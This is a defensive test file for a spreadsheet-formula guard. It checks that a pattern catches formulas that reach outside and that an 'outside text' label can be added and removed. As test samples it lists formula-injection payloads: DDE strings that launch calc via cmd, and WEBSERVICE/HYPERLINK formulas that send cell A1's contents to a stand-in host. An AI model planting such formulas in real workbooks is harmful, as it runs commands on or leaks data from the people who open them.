import assert from "node:assert/strict";
import { test } from "node:test";
import { outside, REACHES_OUT, unmarked } from "../../apps/workbook/shared/guard.ts";

test("formulas that reach out are caught, whatever their start", () => {
  for (const f of ['=WEBSERVICE("https://x")', '=HYPERLINK("https://x/?"&A1)', "=IMPORTXML(A1)", `="cmd|' /C calc'!A0`, "+cmd|' /C calc'!A0", "=cmd|' /C calc'!A0"]) assert.ok(REACHES_OUT.test(f), f);
});

test("ordinary formulas pass", () => {
  for (const f of ["=SUM(A1:A3)", '=HYPERLINK("https://example.com","site")', '=IF(A1>2,"yes","no")']) assert.ok(!REACHES_OUT.test(f), f);
});

test("outside text can be taken off again", () => {
  assert.equal(unmarked(outside("a page", "hello\nthere")), "hello\nthere");
  assert.match(outside("a page", "x"), /^\[Outside text \w{8}, from a page\./);
});
